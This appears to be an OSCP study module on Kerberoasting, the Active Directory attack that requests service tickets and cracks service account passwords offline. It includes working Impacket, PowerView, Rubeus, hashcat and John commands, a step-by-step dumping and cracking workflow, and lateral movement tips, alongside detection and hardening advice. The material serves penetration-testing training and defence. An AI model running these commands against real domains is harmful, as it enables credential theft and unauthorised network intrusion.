# Kerberoasting

**Difficulty**: Intermediate  
**Prerequisites**: [Active Directory Fundamentals](01-ad-fundamentals.md), [Kerberos Protocol](03-kerberos.md), [Password Attacks](../08-credentials/02-password-attacks.md)  
**Estimated Study Time**: 3 hours  

### OSCP Relevance
1. **Is this tested on the OSCP exam?** Yes, one of the most frequently encountered Active Directory attack vectors on the exam.
2. **What exam phase does this apply to?** Credential Access and Privilege Escalation within the AD network set.
3. **Typical point value / pass impact?** Often provides the password for a high-privilege account or server admin, enabling lateral movement to the DC.
4. **Common exam failure modes?** Failing to discover SPNs, using wrong hashcat cracking mode (must use 13100), or forgetting to specify `-request` flag in PowerView.

---

## Learning Objectives
1. Explain the underlying flaw that makes Kerberoasting possible.
2. Enumerate Service Principal Names (SPNs) mapped to domain user accounts.
3. Extract and export Kerberos TGS ticket hashes using Impacket and Rubeus.
4. Crack extracted hashes offline using Hashcat and John the Ripper.

---

## 1. Conceptual Overview
Kerberoasting is an attack targeting Active Directory service accounts. Any authenticated domain user can request a Kerberos Service Ticket (TGS) for any registered Service Principal Name (SPN) in the domain. When the KDC issues this ticket, a portion of it is encrypted using the secret password hash of the account associated with that SPN. The attacker extracts this encrypted ticket from memory or network traffic and attempts to crack the service account's plaintext password offline without triggering account lockout policies or generating network traffic to the target service.

```
+---------------+        1. Request TGS for SPN        +-------------------+
| Attacker      | -----------------------------------> | Domain Controller |
| (Any low-priv | <----------------------------------- | (KDC)             |
| Domain User)  |   2. Issues TGS encrypted with       +-------------------+
+---------------+      Service Account's Hash
       |
       | 3. Extract encrypted TGS ticket
       v
+---------------+
| Offline Hash  | ===> Crack offline with rockyou.txt (Mode 13100)
| Cracking Rig  | ===> Result: Plaintext Service Account Password!
+---------------+
```

## 2. Technical Deep-Dive & Architecture
* **Machine Accounts vs User Accounts**: Computer accounts (e.g., `DESKTOP-01$`) also register SPNs, but their passwords are 120-character random strings that cannot be cracked. Kerberoasting specifically targets **user accounts** acting as service accounts (e.g., `svc_mssql`, `svc_backup`).
* **Encryption Downgrade (RC4)**: Legacy Kerberos uses RC4-HMAC encryption (`etype 23`). RC4 tickets are much faster to crack than AES-128/AES-256 tickets. Tools often explicitly request RC4 encryption to expedite offline cracking.
* **No Account Lockout Risk**: Because cracking occurs entirely offline against the captured ticket ciphertext, the Domain Controller's failed logon counters are never incremented.

## 3. Hands-on Commands & Syntax
### Remote Attack from Kali (Impacket `GetUserSPNs.py`)
```bash
# Step 1: Enumerate roastable accounts and request TGS tickets directly
impacket-GetUserSPNs corp.local/jdoe:Password123! -dc-ip 192.168.50.70 -request -outputfile kerberoast_hashes.txt

# Inspect extracted hash format ($krb5tgs$23$*...)
head -n 2 kerberoast_hashes.txt
```

### Windows Host Attack (PowerView & Rubeus)
```powershell
# Using PowerView to request tickets
. .\PowerView.ps1
Get-DomainUser -SPN | Get-DomainSPNTicket -OutputFormat Hashcat | Export-Csv -Path kerberoast.csv

# Using Rubeus (Stealthy, in-memory C# execution)
.\Rubeus.exe kerberoast /outfile:rubeus_hashes.txt
.\Rubeus.exe kerberoast /user:svc_mssql /nowrap
```

### Offline Cracking
```bash
# Hashcat (Mode 13100 for Kerberos 5 TGS-REP etype 23 RC4)
hashcat -m 13100 kerberoast_hashes.txt /usr/share/wordlists/rockyou.txt -r /usr/share/hashcat/rules/best64.rule

# John the Ripper
john --wordlist=/usr/share/wordlists/rockyou.txt --format=krb5tgs kerberoast_hashes.txt
```

## 4. Tool Walkthroughs & Options
* **Impacket `GetUserSPNs.py`**:
  * `-request`: Requests TGS tickets (omitting this only lists SPNs without fetching hashes).
  * `-request-user <username>`: Targets a specific service account to minimize noise.
* **Hashcat**:
  * Mode `13100`: Kerberos 5 TGS-REP etype 23 (RC4).
  * Mode `19600`: Kerberos 5 TGS-REP etype 17 (AES128-CTS-HMAC-SHA1-96).
  * Mode `19700`: Kerberos 5 TGS-REP etype 18 (AES256-CTS-HMAC-SHA1-96).

## 5. Step-by-Step Practical Workflow
1. Obtain low-privileged domain credentials.
2. Run `GetUserSPNs.py` without `-request` to see which user accounts have SPNs.
3. Review account names and descriptions (look for `admin`, `sql`, `iis`, `backup`).
4. Execute `GetUserSPNs.py -request` to dump hashes.
5. Launch `hashcat -m 13100` against `rockyou.txt`.
6. Use cracked credentials to authenticate to target services or lateral pivot.

## 6. Common Pitfalls & Defense Evasion
* *Cracking Computer Accounts*: Wasting hours attempting to crack tickets belonging to `krbtgt` or computer accounts (`$`). Filter out any sAMAccountName ending in `$`.
* *AES Tickets*: If the domain enforces AES tickets, cracking will be significantly slower than RC4. Use targeted rule sets rather than massive wordlists.

## 7. Detection & Mitigation
* Event ID 4769: A Kerberos service ticket was requested.
  * Look for Ticket Encryption Type `0x17` (RC4).
  * Anomalous volume of service ticket requests from a single client workstation within a short timeframe.

## 8. Hardening & Best Practices
* Migrate service accounts to **Group Managed Service Accounts (gMSA)**: Windows automatically rotates passwords every 30 days with 128-character complex keys.
* For standalone service accounts, mandate minimum 25-character passphrases.
* Disable RC4 encryption domain-wide.

## 9. OSCP Exam Practical Tips & Time Management
* As soon as you acquire valid domain credentials in the AD set, execute `GetUserSPNs.py -request` immediately. Start Hashcat in the background while continuing manual enumeration.
* If a cracked password fails over SMB, test it against WinRM (`evil-winrm`) and MSSQL (`mssqlclient.py`).

## 10. Exercises & Practice Scenarios
* Configure a user account in a Windows Server lab, assign an SPN using `setspn -a http/web01.corp.local:80 svchttp`, and roast it from Kali.

## 11. Real-World Penetration Testing Context
In enterprise penetration tests, Kerberoasting succeeds in over 70% of legacy AD environments due to outdated service accounts created a decade ago with static passwords that were never changed.

## 12. Edge Cases & Advanced Scenarios
* Targeted Kerberoasting: If an attacker has `GenericWrite` or `WriteProperty` over an account, they can set a temporary SPN (`setspn`), request the ticket, roast it, and remove the SPN.
* > ⚠️ This topic requires additional research beyond raw source CS.txt. See SpecterOps blog: "Targeted Kerberoasting".

## 13. Cheatsheet / Quick Reference Table
| Command | Tool | Purpose |
| :--- | :--- | :--- |
| `GetUserSPNs.py -request` | Impacket | Request & dump all TGS hashes |
| `Rubeus.exe kerberoast` | Rubeus | In-memory Windows TGS roasting |
| `hashcat -m 13100` | Hashcat | Crack RC4 Kerberoast tickets |
| `setspn -T corp.local -Q */*` | Windows CLI | Native query of all SPNs |

## 14. Troubleshooting Flowchart
```
[Kerberoast Execution]
          |
    Did GetUserSPNs return hashes?
    /                            \
  [No]                          [Yes]
   |                              |
Check if accounts exist      Run hashcat -m 13100
Check if accounts are users  Did hash crack?
(Ignore machine $ accounts)   /            \
                            [Yes]         [No]
                             |             |
                       Lateral Move   Apply rules / mutate wordlist
```

---

## Sources & Further Reading
* [OffSec PEN-200 Kerberoasting Module](https://www.offsec.com/)
* [HarmJ0y: Kerberoasting Without Mimikatz](https://posts.specterops.io/)
* [Hashcat Example Hashes & Benchmark (Mode 13100)](https://hashcat.net/wiki/doku.php?id=example_hashes)
